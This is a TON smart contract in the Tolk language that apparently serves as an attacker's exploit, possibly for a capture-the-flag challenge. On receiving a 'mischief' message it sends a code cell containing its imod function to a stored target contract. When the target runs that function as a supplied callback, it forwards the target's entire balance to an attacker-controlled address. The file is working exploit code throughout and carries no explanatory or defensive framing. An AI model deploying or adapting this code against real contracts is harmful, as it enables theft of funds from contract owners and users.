struct Storage {
    hackContract: address
    sendContract: address
}

fun Storage.load() {
    return Storage.fromCell(contract.getData())

}

fun Storage.save(self) {
    contract.setData(self.toCell())
}

fun imod(): int {
    val storage = lazy Storage.load();
    val msg = createMessage({
        bounce: false,
        value: ton("0.01"),
        dest: storage.sendContract,
    });
    msg.send(SEND_MODE_CARRY_ALL_BALANCE);
    commitContractDataAndActions();
    return 998244353;
}


fun cellOfImod(guesser: (() -> int)): cell asm
"<{ imod INLINECALLDICT }>c PUSHREF";

fun onInternalMessage(in: InMessage) {
    if (in.body.isEmpty()) {
        return;
    }
    val storage = lazy Storage.load();

    if (in.body.bitsEqual("mischief")) {
        val code = cellOfImod(imod);
        val emit = createExternalLogMessage({
            dest: ExtOutLogBucket { topic: 1 },
            body: code
        });
        emit.send(SEND_MODE_IGNORE_ERRORS);

        val body = beginCell().storeUint(0, 32).storeRef(code).endCell();
        val msg = createMessage({
            bounce: false,
            value: ton("0.01"),
            dest: storage.hackContract,
            body: body
        });
        msg.send(SEND_MODE_REGULAR);
        return;
    }

    throw 404;
}

get fun hackContract(): address {
    val storage = lazy Storage.load();
    return storage.hackContract;
}

get fun sendContract(): address {
    val storage = lazy Storage.load();
    return storage.sendContract;
}
